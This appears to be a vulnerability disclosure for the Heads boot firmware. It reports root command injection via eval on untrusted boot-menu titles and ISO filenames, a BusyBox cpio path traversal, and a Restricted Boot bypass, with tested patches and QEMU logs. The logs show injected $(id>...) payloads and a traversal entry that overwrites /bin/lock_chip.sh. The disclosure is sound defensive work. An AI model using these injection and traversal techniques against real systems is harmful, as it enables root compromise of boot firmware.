Booting or scanning untrusted USB or ISO media in Heads (`ca3541e7`, `Heads-v0.2.1-3340-gca3541e`) runs attacker-controlled commands or overwrites live rootfs executables as `root` inside the Heads initrd before `lock_chip.sh` and `tpmr.sh kexec_finalize` (and while `/tmp/secret/gpg_pin` is cached when `CONFIG_HAVE_GPG_KEY_BACKUP=y`), and `kexec-iso-init.sh` still prompts to boot unsigned ISOs when `CONFIG_RESTRICTED_BOOT=y`:

1. `kexec-parse-boot.sh:123`, `kexec-parse-bls.sh:53,59,81`, `kexec-boot.sh:195`, `_build_final_cmdline()` (`initrd/etc/functions.sh:3722-3723`), and `kexec-iso-init.sh:1021,1030` pass untrusted menu titles, kernel arguments, `default_kernelopts`, or ISO filenames into `eval` or unescaped `sed`. Detached `.asc`/`.sig` signatures cover only ISO file contents and not the filename, so renaming a validly signed ISO and signature to `Qubes$(cmd).iso` passes `gpgv.sh` and runs `cmd` as `root` in `kexec-boot.sh`.
2. `unpack_initramfs.sh` (called at `kexec-iso-init.sh:296` during ISO probing) extracts untrusted ISO initramfs archives with BusyBox 1.36.1 `cpio -i -d`, which omits `strip_unsafe_prefix()` and enables `ARCHIVE_EXTRACT_NEWER` over Heads' `SOURCE_DATE_EPOCH=0` files, allowing `../../bin/*` entries to overwrite live Heads rootfs scripts such as `/bin/lock_chip.sh`.
3. `kexec-iso-init.sh:115-139` does not check `CONFIG_RESTRICTED_BOOT=y` before prompting with `UNSIGNED ISO WARNING` to boot an unsigned ISO.

### Tested patches (anonymous RFC)

Heads requires a real-name DCO `Signed-off-by:` and this account contributes anonymously, so two tested patches are shared here without `Signed-off-by:` for a maintainer to adopt under their own name if useful:

- [01-heads.patch](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/60b85d4f914bf9e93cdc08725b8cc08bc005cf7d/proofs/linuxboot__heads__2280/patches/01-heads.patch) (replaces `eval`, unescaped `sed`, and `xargs` with POSIX `set --`, literal substitution, and quoting under both `CONFIG_BASH=y` and `CONFIG_BASH=n` BusyBox `ash`)
- [02-heads.patch](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/60b85d4f914bf9e93cdc08725b8cc08bc005cf7d/proofs/linuxboot__heads__2280/patches/02-heads.patch) (BusyBox 1.36.1 `get_header_cpio.c` traversal strip + `unpack_initramfs.sh` raw-header `..` guard + `CONFIG_RESTRICTED_BOOT=y` check in `kexec-iso-init.sh`)

### QEMU `qemu-coreboot-fbwhiptail-tpm2` + `swtpm` verification

Stock and patched `qemu-coreboot-fbwhiptail-tpm2` ROMs were built from `ca3541e7` in `tlaurion/heads-dev-env@sha256:96f8f91c6464...` and booted in QEMU `8.2.2` (`q35`, KVM) with `swtpm 0.7.3` (TPM 2.0) and xHCI `usb-storage`, alongside cross-shell (`bash`, BusyBox `ash`) parser tests across 13 boot entries and `tests/iso-test/iso-boot-test.sh` against `Qubes-R4.3.2-x86_64.iso` (`49/49` pass).

| QEMU test (`Heads-v0.2.1-3340-gca3541e`) | Stock ROM | Patched ROM (`01` + `02`) |
|---|---|---|
| Graphical `fbwhiptail` `Boot from USB` (`gui-init.sh` -> `media-scan.sh`) | Executes `$(id>...)` in USB `grub.cfg` title and `linux` line as `uid=0(root)` while building menu | Zero execution (`/tmp/pwn_gui_*` absent); `fbwhiptail` renders literal `$(id>...)` string |
| USB `grub.cfg` & BLS parsers (`kexec-parse-boot.sh`, `kexec-parse-bls.sh`) | `grub.cfg` and BLS `title`/`options` execute `uid=0(root)`; `@` in `default_kernelopts` aborts `sed` | Parses `grub.cfg`, BLS `title`/`options`, and `@` in `default_kernelopts` literally (`EXIT=0`) |
| Renamed signed ISO (`Qubes$(id>pwn_iso_marker).iso` + `.sig`) | Passes `gpgv.sh` (`0`), runs `eval kexec`, executes `uid=0(root)`, strips `acpi_osi="!Windows 2020"` quotes | Passes `gpgv.sh` (`0`), runs `kexec -d -l` directly without `eval`, preserves quotes, marker absent |
| BusyBox 1.36.1 `cpio -i -d` (`unpack_initramfs.sh` & `busybox cpio`) | `../../bin/lock_chip.sh` overwrites live `/bin/lock_chip.sh` (`f95488c0...` -> `4ccd10db...`) | `unpack_initramfs.sh` aborts (`UNPACK_RC=1`); `busybox cpio` strips `../../`; `/bin/lock_chip.sh` stays `f95488c0...` |
| `CONFIG_RESTRICTED_BOOT=y` unsigned ISO (`kexec-iso-init.sh`) | Enters `UNSIGNED ISO WARNING` prompt (`STILL_RUNNING_AT_PROMPT=yes`) | Exits immediately (`Unsigned ISO boot not allowed with Restricted Boot.`, `rc=1`) |
| Normal signed ISO `kexec -e` boot (`clean-signed.iso` + `.sig`) | Boots `Linux version 6.1.8-Heads` on `ttyS0` (quotes lost on `acpi_osi=!Windows 2020`) | Boots `Linux version 6.1.8-Heads` on `ttyS0` with `acpi_osi="!Windows 2020"` preserved |

Key lines observed in QEMU (`qemu-coreboot-fbwhiptail-tpm2`, `Linux 6.1.8-Heads`):

```text
# Stock ROM (ca3541e7):
cat /tmp/pwn_gui_usb_title        -> uid=0(root) gid=0(root)
cat /tmp/pwn_iso_marker           -> uid=0(root) gid=0(root)   (after gpgv.sh GPGV_EXIT=0)
sha256sum /bin/lock_chip.sh       -> 4ccd10db4eab4d56ef9d11d8e024e0c5e0a40a2d24a812dc5abbcd8dd2027be0 (echo PWNED_BY_CPIO_TRAVERSAL)
kexec-iso-init.sh (RESTRICTED=y)  -> whiptail --title UNSIGNED ISO WARNING (STILL_RUNNING_AT_PROMPT=yes)

# Patched ROM (ca3541e7 + 01-heads.patch + 02-heads.patch):
ls /tmp/pwn_gui_* /tmp/pwn_iso_marker -> No such file or directory
unpack_initramfs.sh               -> !!! ERROR: Refusing initramfs archive with '..' path traversal !!! (UNPACK_RC=1)
/bin/busybox cpio -i -d           -> cpio: removing leading '../../' from member names (/bin/lock_chip.sh stays f95488c0...)
kexec-iso-init.sh (RESTRICTED=y)  -> !!! ERROR: Unsigned ISO boot not allowed with Restricted Boot. !!! (EXITED_IMMEDIATELY_RC=1)
kexec-boot.sh (clean-signed.iso)  -> [    0.000000] Command line: console=ttyS0 console=ttyS0 acpi_osi="!Windows 2020" console=tty systemd.zram=0 debug
```

Untested scope: physical SPI-flash boards (ThinkPad, Librem, NovaCustom, MSI), hardware discrete/firmware TPM chips, and physical USB security tokens (HOTP or GPG smartcard key backup) were not tested. Full build logs, QEMU harnesses, serial logs, and ROM SHA-256 sums: [proofs/linuxboot__heads__2280/README.md](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/60b85d4f914bf9e93cdc08725b8cc08bc005cf7d/proofs/linuxboot__heads__2280/README.md).

<details><summary>QEMU graphical USB boot flow (gui-init.sh -> Boot from USB) and 1024x768 fbwhiptail captures</summary>

Unmodified `qemu-coreboot-fbwhiptail-tpm2` boot driven via QEMU `sendkey ret` on `u Boot from USB` with an ext4 USB disk containing `Crafted USB $(id>/tmp/pwn_gui_usb_title;tpm2_getcap properties-variable>/tmp/pwn_gui_tpm2)` in `/boot/grub/grub.cfg`:

```text
=== Stock ROM (heads-qemu-coreboot-fbwhiptail-tpm2-202612110819-v0.2.1-3340-gca3541e.rom) ===
bash-5.1# ls -la /tmp/pwn_gui_* /tmp/kexec_options.txt 2>&1 || true
-rw-r--r--    1 root     root           127 Dec 12 17:14 /tmp/kexec_options.txt
-rw-r--r--    1 root     root             0 Dec 12 17:14 /tmp/pwn_gui_tpm2
-rw-r--r--    1 root     root            23 Dec 12 17:14 /tmp/pwn_gui_usb_append
-rw-r--r--    1 root     root            23 Dec 12 17:14 /tmp/pwn_gui_usb_title
bash-5.1# cat /tmp/pwn_gui_usb_title
uid=0(root) gid=0(root)
bash-5.1# cat /tmp/pwn_gui_usb_append
uid=0(root) gid=0(root)
bash-5.1# cat /tmp/kexec_options.txt
Normal OS Entry|elf|kernel /boot/vmlinuz|append console=ttyS0 ro
Crafted USB |elf|kernel /boot/vmlinuz|append console=ttyS0 ro

=== Patched ROM (heads-qemu-coreboot-fbwhiptail-tpm2-202612110819-v0.2.1-3340-gca3541e-dirty.rom) ===
bash-5.1# ls -la /tmp/pwn_gui_* /tmp/kexec_options.txt 2>&1 || true
ls: /tmp/pwn_gui_*: No such file or directory
-rw-r--r--    1 root     root           235 Dec 12 17:15 /tmp/kexec_options.txt
bash-5.1# cat /tmp/kexec_options.txt
Normal OS Entry|elf|kernel /boot/vmlinuz|append console=ttyS0 ro
Crafted USB $(id>/tmp/pwn_gui_usb_title;tpm2_getcap properties-variable>/tmp/pwn_gui_tpm2)|elf|kernel /boot/vmlinuz|append console=ttyS0 $(id>/tmp/pwn_gui_usb_append) ro
```

Stock `fbwhiptail` USB boot menu (`$(id>...)` already executed and stripped from entry 2):
![Stock Heads fbwhiptail USB boot menu](https://github.com/faycalbaklouti/qubes-os-security-lab/raw/60b85d4f914bf9e93cdc08725b8cc08bc005cf7d/proofs/linuxboot__heads__2280/heads-e2e/gui-usb-stock/heads-stock-02-usb-scan.png)

Patched `fbwhiptail` USB boot menu (literal unexecuted entry 2):
![Patched Heads fbwhiptail USB boot menu](https://github.com/faycalbaklouti/qubes-os-security-lab/raw/60b85d4f914bf9e93cdc08725b8cc08bc005cf7d/proofs/linuxboot__heads__2280/heads-e2e/gui-usb-patched/heads-patched-02-usb-scan.png)

</details>

<details><summary>QEMU 6-section initrd matrix (GRUB, BLS, renamed signed ISO, BusyBox cpio, Restricted Boot)</summary>

```text
=== Stock ROM (Heads-v0.2.1-3340-gca3541e, Linux 6.1.8-Heads, swtpm ownerAuthSet: 0) ===
[SEC1_GRUB_EVAL] kexec-parse-boot.sh /media/case1_grub_usb /media/case1_grub_usb/boot/grub/grub.cfg
Clean Linux|elf|kernel /boot/vmlinuz|append root=/dev/sda1 ro
Install OS |elf|kernel /boot/vmlinuz|append root=/dev/sda1 ro
TITLE_MARKER: uid=0(root) gid=0(root)
APPEND_MARKER: uid=0(root) gid=0(root)

[SEC2_BLS_EVAL_SED] kexec-parse-bls.sh /media/case2_bls_usb <cfg> /media/case2_bls_usb/boot/loader/entries
--- 2a: default_kernelopts with @ ---
sed: bad option in substitution expression
--- 2b: BLS title + options eval ---
Fedora |elf|kernel /boot/vmlinuz|append ro console=ttyS0
BLS_TITLE_MARKER: uid=0(root) gid=0(root)
BLS_OPT_MARKER: uid=0(root) gid=0(root)

[SEC3_RENAMED_SIGNED_ISO] RENAMED_ISO='/media/Qubes$(id>pwn_iso_marker).iso'
gpg: Good signature from "Heads QA Test Distro Key <heads-qa@example.invalid>" [unknown]
GPGV_EXIT=0
ISO_NAME_MARKER: uid=0(root) gid=0(root)

[SEC4_CPIO_TRAVERSAL] unpack_initramfs.sh /tmp/iso_mnt/boot/initrd.img "$UNPACK_DIR"
LOCK_CHIP_BEFORE: f95488c0770fdaef105d9ea0ad56540954a4b78f61b81133f926a364f84d8d46  /bin/lock_chip.sh
LOCK_CHIP_AFTER_UNPACK_INITRAMFS: 4ccd10db4eab4d56ef9d11d8e024e0c5e0a40a2d24a812dc5abbcd8dd2027be0  /bin/lock_chip.sh
#!/bin/bash
echo PWNED_BY_CPIO_TRAVERSAL

[SEC5_RESTRICTED_BOOT_ISO] CONFIG_RESTRICTED_BOOT=y kexec-iso-init.sh /media/hostile-cpio.iso hostile-cpio.iso /dev/sda
STILL_RUNNING_AT_PROMPT=yes

=== Patched ROM (Heads-v0.2.1-3340-gca3541e-dirty) ===
[SEC1_GRUB_EVAL]
Clean Linux|elf|kernel /boot/vmlinuz|append root=/dev/sda1 ro
Install OS $(id>/tmp/pwn_grub_title)|elf|kernel /boot/vmlinuz|append root=/dev/sda1 $(id>/tmp/pwn_grub_append) ro
EXIT=0  TITLE_MARKER: ABSENT  APPEND_MARKER: ABSENT

[SEC2_BLS_EVAL_SED]
--- 2a: default_kernelopts with @ ---
Fedora $(id>/tmp/pwn_bls_title)|elf|kernel /boot/vmlinuz|append ro console=ttyS0 param@val $(id>/tmp/pwn_bls_opt)
--- 2b: BLS title + options eval ---
Fedora $(id>/tmp/pwn_bls_title)|elf|kernel /boot/vmlinuz|append ro console=ttyS0 $(id>/tmp/pwn_bls_opt)
EXIT=0  BLS_TITLE_MARKER: ABSENT  BLS_OPT_MARKER: ABSENT

[SEC3_RENAMED_SIGNED_ISO]
GPGV_EXIT=0  ISO_NAME_MARKER: ABSENT

[SEC4_CPIO_TRAVERSAL]
UNPACK_RC=1
LOCK_CHIP_AFTER_UNPACK_INITRAMFS: f95488c0770fdaef105d9ea0ad56540954a4b78f61b81133f926a364f84d8d46  /bin/lock_chip.sh
DIRECT_BUSYBOX_CPIO_TEST: cpio: removing leading '../../' from member names
f95488c0770fdaef105d9ea0ad56540954a4b78f61b81133f926a364f84d8d46  /bin/lock_chip.sh

[SEC5_RESTRICTED_BOOT_ISO]
EXITED_IMMEDIATELY_RC=1  BOOT_NOT_MOUNTED
```

Stock VGA console after Sections 3-5 (`eval kexec`, silent `initrd.img` traversal unpack, `UNSIGNED ISO WARNING` under `CONFIG_RESTRICTED_BOOT=y`):
![Stock Heads console Sections 3-5](https://github.com/faycalbaklouti/qubes-os-security-lab/raw/60b85d4f914bf9e93cdc08725b8cc08bc005cf7d/proofs/linuxboot__heads__2280/heads-e2e/matrix-stock/heads-stock-sec5.png)

Patched VGA console after Sections 3-5 (direct `kexec -d -l` with quotes intact, `Refusing initramfs archive with '..' path traversal`, `Unsigned ISO boot not allowed with Restricted Boot.`):
![Patched Heads console Sections 3-5](https://github.com/faycalbaklouti/qubes-os-security-lab/raw/60b85d4f914bf9e93cdc08725b8cc08bc005cf7d/proofs/linuxboot__heads__2280/heads-e2e/matrix-patched/heads-patched-sec5.png)

</details>

<details><summary>Normal signed-ISO kexec regression in QEMU + cross-shell & Qubes R4.3.2 ISO test suite</summary>

```text
=== QEMU Section 6: Patched ROM clean-signed.iso -> gpgv.sh -> unpack_initramfs.sh -> kexec-boot.sh -> kexec -e ===
gpg: Good signature from "Heads QA Test Distro Key <heads-qa@example.invalid>" [unknown]
CLEAN_GPGV_EXIT=0
CLEAN_UNPACK_EXIT=0
-rw-r--r--    1 root     root            13 Dec 12 17:18 /tmp/tmp.KBlPfe/lib/modules/6.1.8/ext4.ko
CLEAN_ENTRY=Clean Qubes-style Boot|elf|kernel /boot/vmlinuz|initrd /boot/initrd.img|append console=ttyS0 acpi_osi="!Windows 2020" quiet
STARTING_REAL_KEXEC_BOOT
[    0.000000] Linux version 6.1.8-Heads (linux-qemu.config@linuxboot) (x86_64-linux-musl-gcc (GCC) 9.4.0, GNU ld (GNU Binutils) 2.44) #0 SMP 1970-00-00
[    0.000000] Command line: console=ttyS0 console=ttyS0 acpi_osi="!Windows 2020" console=tty systemd.zram=0 debug

=== Host cross-shell & tests/iso-test/iso-boot-test.sh regression ===
PASS: v2 (bash + BusyBox 1.36.1 applets) parser output and kexec argv across 13 entries (Qubes R4.3.2 ISO, Qubes R4.3 Xen, Ubuntu ISO, isolinux, Fedora 41 BLS) are byte-identical to upstream
PASS: v2 (BusyBox 1.36.1 ash + BusyBox 1.36.1 applets) parser output and kexec argv across 13 entries are byte-identical to upstream
PASS: tests/iso-test/iso-boot-test.sh against Qubes-R4.3.2-x86_64.iso (49/49 checks, all 6 entries [OK])
```

Full QEMU serial logs: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/60b85d4f914bf9e93cdc08725b8cc08bc005cf7d/proofs/linuxboot__heads__2280/heads-e2e/matrix_results.json
Cross-shell & `iso-boot-test.sh` logs: https://github.com/faycalbaklouti/qubes-os-security-lab/tree/d99ad3fbd31c8735d513987f80ec8c77890721b6/proofs/linuxboot__heads__issue-2280

</details>

Written with AI assistance.
